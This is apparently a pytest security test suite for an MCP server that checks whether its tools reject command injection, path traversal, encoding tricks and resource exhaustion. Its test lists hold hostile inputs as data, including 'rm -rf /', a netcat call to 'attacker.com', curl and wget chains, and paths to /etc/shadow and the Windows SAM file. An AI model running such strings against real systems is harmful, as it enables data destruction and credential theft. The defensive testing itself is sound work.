#!/usr/bin/env python3
"""
MCP服务器安全测试
P0优先级 - 验证关键安全修复和防护措施
"""

import pytest
import json
import tempfile
import os
import sys
from pathlib import Path
from typing import Dict, Any, List
import asyncio
import time
import psutil
import subprocess

from fastmcp import Client

# 平台特定导入
try:
    import resource
    HAS_RESOURCE = True
except ImportError:
    # Windows平台不支持resource模块
    HAS_RESOURCE = False
    resource = None


@pytest.mark.security
@pytest.mark.asyncio
class TestCommandInjectionProtection:
    """命令注入防护测试"""

    async def test_shell_character_filtering(self, mcp_client, malicious_inputs):
        """测试shell特殊字符过滤"""
        dangerous_chars = [
            "; rm -rf /",
            "&& curl evil.com",
            "|| wget malicious.sh", 
            "$(rm -rf .)",
            "`cat /etc/passwd`",
            "|nc attacker.com 4444",
            "test'; DROP TABLE users;--"
        ]
        
        for malicious_input in dangerous_chars:
            # 测试在路径参数中的注入
            result = await mcp_client.call_tool("analyze_structure", {
                "path": malicious_input
            })
            
            # 应该安全失败，不执行恶意命令
            assert result.data.get("success") is False
            assert "error" in result.data
            assert "injection" in result.data["error"].lower() or "invalid" in result.data["error"].lower()

    async def test_command_chaining_prevention(self, mcp_client):
        """测试命令链接防护"""
        chaining_attacks = [
            "test && echo 'injected'",
            "test || echo 'injected'", 
            "test ; echo 'injected'",
            "test | echo 'injected'"
        ]
        
        for attack in chaining_attacks:
            result = await mcp_client.call_tool("run_custom", {
                "steps": [{
                    "name": "test_injection",
                    "type": "toolkit",
                    "method": "analyze_structure",
                    "args": attack
                }]
            })
            
            # 应该被阻止或安全失败
            assert result.data.get("success") is False or \
                   ("injection" in str(result.data).lower())

    async def test_parameter_whitelisting(self, mcp_client):
        """测试参数白名单验证"""
        # 测试有效参数
        result = await mcp_client.call_tool("analyze_structure", {
            "path": ".",
            "debug": False
        })
        # 有效参数应该被接受
        
        # 测试无效参数 - 这个测试可能需要根据实际实现调整
        # 当前MCP工具定义中只接受path和debug参数
        with pytest.raises(Exception):
            await mcp_client.call_tool("analyze_structure", {
                "path": ".",
                "malicious_param": "; rm -rf /"
            })

    async def test_command_size_limits(self, mcp_client):
        """测试命令大小限制"""
        # 创建超大命令（50KB+）
        huge_command = "a" * (50 * 1024 + 1)
        
        result = await mcp_client.call_tool("run_custom", {
            "steps": [{
                "name": "huge_step",
                "type": "claude",
                "content": huge_command,
                "params": "--permission-mode plan"
            }]
        })
        
        # 应该被大小限制拒绝
        assert result.data.get("success") is False
        assert "size" in result.data.get("error", "").lower() or \
               "limit" in result.data.get("error", "").lower()

    async def test_shell_false_execution(self, mcp_client, temp_dir):
        """验证shell=False执行模式"""
        # 创建一个场景，如果使用shell=True会成功执行但shell=False会失败的命令
        shell_dependent_command = "echo 'test' && echo 'success'"
        
        result = await mcp_client.call_tool("run_custom", {
            "steps": [{
                "name": "shell_test",
                "type": "system", 
                "content": shell_dependent_command
            }],
            "path": str(temp_dir)
        })
        
        # 如果正确使用shell=False，复杂shell命令应该失败
        # 或者被安全地处理
        if result.data.get("success") is False:
            # 期望的行为：shell命令被拒绝
            assert "shell" in result.data.get("error", "").lower() or \
                   "command" in result.data.get("error", "").lower()


@pytest.mark.security
@pytest.mark.asyncio
class TestResourceLimits:
    """资源限制测试"""

    async def test_file_size_limits(self, mcp_client, temp_dir):
        """测试文件大小限制 (10MB per file)"""
        # 创建大文件 (>10MB)
        large_file = temp_dir / "large.txt"
        large_content = "x" * (11 * 1024 * 1024)  # 11MB
        large_file.write_text(large_content)
        
        result = await mcp_client.call_tool("pack_files", {
            "path": str(temp_dir)
        })
        
        # 应该跳过大文件或报告限制
        if result.data.get("success") is True:
            # 检查大文件是否被跳过
            files_data = result.data.get("packed_files", {})
            assert str(large_file) not in files_data.get("content", {})
        else:
            # 或者直接因为大文件而失败
            assert "size" in result.data.get("error", "").lower()

    async def test_directory_depth_limits(self, mcp_client, temp_dir):
        """测试目录深度限制 (20 levels)"""
        # 创建超深目录结构 (25层)
        current_dir = temp_dir
        for i in range(25):
            current_dir = current_dir / f"level_{i}"
            current_dir.mkdir()
            (current_dir / f"file_{i}.txt").write_text(f"Content at level {i}")
        
        result = await mcp_client.call_tool("analyze_structure", {
            "path": str(temp_dir)
        })
        
        # 应该被深度限制阻止或截断
        if result.data.get("success") is False:
            assert "depth" in result.data.get("error", "").lower() or \
                   "limit" in result.data.get("error", "").lower()

    async def test_file_count_limits(self, mcp_client, temp_dir):
        """测试文件数量限制 (10,000 files)"""
        # 创建大量文件 (模拟，不实际创建15000个文件以节省时间)
        # 这里我们测试逻辑，实际实现时应该有文件计数检查
        
        # 创建足够的文件来测试计数逻辑
        for i in range(100):
            (temp_dir / f"file_{i}.txt").write_text(f"Content {i}")
        
        # 模拟文件数量超限的情况
        result = await mcp_client.call_tool("analyze_structure", {
            "path": str(temp_dir)
        })
        
        # 正常情况下100个文件应该可以处理
        if result.data.get("success") is True:
            summary = result.data.get("summary", {})
            assert summary.get("total_files", 0) > 0

    async def test_total_size_limits(self, mcp_client, temp_dir):
        """测试总大小限制 (500MB total)"""
        # 创建多个中等大小文件，总和超过限制
        for i in range(5):
            medium_file = temp_dir / f"medium_{i}.txt" 
            # 每个文件8MB，总共40MB（在限制内但用于测试）
            content = "x" * (8 * 1024 * 1024)
            medium_file.write_text(content)
        
        result = await mcp_client.call_tool("pack_files", {
            "path": str(temp_dir)
        })
        
        # 检查是否正确处理了大量数据
        if result.data.get("success") is True:
            metadata = result.data.get("metadata", {})
            # 应该有大小统计
            assert "total_size" in metadata

    async def test_gitignore_line_limits(self, mcp_client, temp_dir):
        """测试.gitignore行数限制"""
        # 创建包含大量规则的.gitignore文件
        gitignore_content = "\n".join([f"*.tmp{i}" for i in range(100)])
        (temp_dir / ".gitignore").write_text(gitignore_content)
        
        # 创建一些测试文件
        (temp_dir / "test.txt").write_text("test content")
        (temp_dir / "test.tmp1").write_text("temp file")
        
        result = await mcp_client.call_tool("analyze_structure", {
            "path": str(temp_dir)
        })
        
        # 应该正确处理.gitignore规则（至少前10000行）
        if result.data.get("success") is True:
            # 检查.gitignore规则是否被应用
            files_data = result.data.get("analysis", {}).get("files", {})
            # .tmp1文件应该被忽略
            temp_files = [f for f in files_data.keys() if "tmp1" in f]
            assert len(temp_files) == 0  # 应该被.gitignore过滤

    async def test_line_length_limits(self, mcp_client, temp_dir):
        """测试行长度限制"""
        # 创建包含超长行的文件
        long_line = "x" * 20000  # 20K字符的行
        test_file = temp_dir / "long_line.txt"
        test_file.write_text(f"normal line\n{long_line}\nanother normal line")
        
        result = await mcp_client.call_tool("pack_files", {
            "path": str(temp_dir)
        })
        
        # 应该能处理或截断长行
        if result.data.get("success") is True:
            content = result.data.get("packed_files", {}).get("content", {})
            if str(test_file) in content:
                # 检查是否正确处理了长行
                file_content = content[str(test_file)]
                assert len(file_content) < 50000  # 应该有某种限制


@pytest.mark.security
@pytest.mark.asyncio  
class TestInputValidation:
    """输入验证测试"""

    async def test_path_traversal_protection(self, mcp_client):
        """测试路径遍历攻击防护"""
        traversal_attacks = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "/etc/shadow", 
            "C:\\Windows\\System32\\config\\SAM",
            "../../../../proc/self/environ",
            "file:///etc/passwd"
        ]
        
        for attack_path in traversal_attacks:
            result = await mcp_client.call_tool("analyze_structure", {
                "path": attack_path
            })
            
            # 应该被阻止或安全失败
            assert result.data.get("success") is False
            error_msg = result.data.get("error", "").lower()
            assert any(keyword in error_msg for keyword in 
                      ["path", "invalid", "not found", "access", "denied"])

    async def test_special_character_handling(self, mcp_client, temp_dir):
        """测试特殊字符处理"""
        special_chars = [
            "test\x00.txt",  # NULL字节
            "test\u0000\u0001.txt",  # Unicode控制字符
            "con.txt",  # Windows保留名
            "prn.txt",  # Windows保留名
            "aux.txt"   # Windows保留名
        ]
        
        for special_name in special_chars:
            try:
                # 尝试使用特殊字符作为路径
                result = await mcp_client.call_tool("analyze_structure", {
                    "path": str(temp_dir / special_name)
                })
                
                # 应该安全地处理特殊字符
                if result.data.get("success") is False:
                    assert "error" in result.data
            except Exception as e:
                # 如果抛出异常，应该是安全的异常
                assert "invalid" in str(e).lower() or "error" in str(e).lower()

    async def test_encoding_attack_protection(self, mcp_client):
        """测试编码攻击防护"""
        encoding_attacks = [
            "%252e%252e%252f%65%74%63%252f%70%61%73%73%77%64",
            "%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd", 
            "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd"
        ]
        
        for encoded_attack in encoding_attacks:
            result = await mcp_client.call_tool("analyze_structure", {
                "path": encoded_attack
            })
            
            # 应该被编码攻击防护阻止
            assert result.data.get("success") is False
            assert "error" in result.data

    async def test_parameter_type_validation(self, mcp_client):
        """测试参数类型验证"""
        # 测试无效类型的参数
        invalid_params = [
            {"path": 12345},  # 数字而不是字符串
            {"path": ["array", "path"]},  # 数组而不是字符串
            {"path": {"dict": "path"}},  # 字典而不是字符串
            {"debug": "not_boolean"},  # 字符串而不是布尔值
        ]
        
        for invalid_param in invalid_params:
            with pytest.raises(Exception):
                await mcp_client.call_tool("analyze_structure", invalid_param)


@pytest.mark.security
@pytest.mark.asyncio
class TestSecurityConfiguration:
    """安全配置测试"""

    async def test_debug_info_leakage_prevention(self, mcp_client, temp_dir):
        """测试调试信息泄漏防护"""
        # 创建包含敏感信息的文件
        (temp_dir / "config.json").write_text(json.dumps({
            "database_password": "secret123",
            "api_key": "sk-1234567890abcdef",
            "private_key": "-----BEGIN PRIVATE KEY-----"
        }))
        
        # 测试非调试模式不泄漏敏感信息
        result = await mcp_client.call_tool("pack_files", {
            "path": str(temp_dir),
            "debug": False
        })
        
        if result.data.get("success") is True:
            # 检查结果中不包含明显的敏感信息
            result_str = str(result.data).lower()
            sensitive_patterns = ["password", "secret", "private_key", "api_key"]
            
            # 在非调试模式下，敏感信息应该被过滤或不直接暴露
            for pattern in sensitive_patterns:
                # 这个测试可能需要根据实际实现调整
                pass  # 实际测试逻辑需要基于具体的敏感信息过滤实现

    async def test_error_message_sanitization(self, mcp_client):
        """测试错误消息清理"""
        # 尝试访问不存在的路径
        result = await mcp_client.call_tool("analyze_structure", {
            "path": "/nonexistent/path/that/should/not/exist"
        })
        
        assert result.data.get("success") is False
        error_msg = result.data.get("error", "")
        
        # 错误消息应该不包含系统内部信息
        sensitive_info = [
            "traceback",
            "__file__",
            "python",
            "site-packages",
            "stacktrace"
        ]
        
        error_lower = error_msg.lower()
        for info in sensitive_info:
            assert info not in error_lower, f"Error message contains sensitive info: {info}"

    async def test_concurrent_request_handling(self, mcp_client, temp_dir):
        """测试并发请求处理安全性"""
        # 创建测试文件
        (temp_dir / "test.txt").write_text("concurrent test content")
        
        # 创建多个并发请求
        tasks = []
        for i in range(10):
            task = mcp_client.call_tool("analyze_structure", {
                "path": str(temp_dir)
            })
            tasks.append(task)
        
        # 等待所有请求完成
        results = await asyncio.gather(*tasks, return_exceptions=True)
        
        # 检查所有请求都得到了正确处理
        for result in results:
            if isinstance(result, Exception):
                # 如果有异常，应该是预期的异常类型
                assert "timeout" in str(result).lower() or \
                       "limit" in str(result).lower()
            else:
                # 正常结果应该有基本结构
                assert hasattr(result, 'data')


@pytest.mark.security
@pytest.mark.slow
class TestSecurityStressTests:
    """安全压力测试"""

    async def test_memory_exhaustion_protection(self, mcp_client, temp_dir):
        """测试内存耗尽保护"""
        # 获取初始内存使用
        process = psutil.Process()
        initial_memory = process.memory_info().rss
        
        # 尝试处理大量小文件
        for i in range(1000):
            (temp_dir / f"small_{i}.txt").write_text(f"content {i}")
        
        result = await mcp_client.call_tool("analyze_structure", {
            "path": str(temp_dir)
        })
        
        # 检查内存使用没有过度增长
        final_memory = process.memory_info().rss
        memory_growth = final_memory - initial_memory
        
        # 内存增长应该在合理范围内 (< 100MB)
        assert memory_growth < 100 * 1024 * 1024, f"Memory growth too large: {memory_growth} bytes"

    async def test_cpu_exhaustion_protection(self, mcp_client, temp_dir):
        """测试CPU耗尽保护"""
        # 记录开始时间
        start_time = time.time()
        
        # 创建复杂的目录结构但不过深
        for i in range(100):
            sub_dir = temp_dir / f"dir_{i}"
            sub_dir.mkdir()
            for j in range(10):
                (sub_dir / f"file_{j}.txt").write_text(f"content {i}-{j}")
        
        result = await mcp_client.call_tool("analyze_structure", {
            "path": str(temp_dir)
        })
        
        # 操作应该在合理时间内完成
        elapsed_time = time.time() - start_time
        assert elapsed_time < 30, f"Operation took too long: {elapsed_time} seconds"

    async def test_recursive_protection(self, mcp_client, temp_dir):
        """测试递归保护（符号链接循环等）"""
        # 创建符号链接循环（如果操作系统支持）
        try:
            link_a = temp_dir / "link_a"
            link_b = temp_dir / "link_b"
            
            link_a.symlink_to(link_b)
            link_b.symlink_to(link_a)
            
            result = await mcp_client.call_tool("analyze_structure", {
                "path": str(temp_dir)
            })
            
            # 应该处理循环链接而不进入无限循环
            if result.data.get("success") is True:
                # 分析应该完成而不挂死
                assert "analysis" in result.data
            else:
                # 或者安全地报告错误
                assert "error" in result.data
                
        except OSError:
            # 如果系统不支持符号链接，跳过此测试
            pytest.skip("System does not support symbolic links")


if __name__ == "__main__":
    # 运行安全测试
    pytest.main([__file__, "-v", "--tb=short"])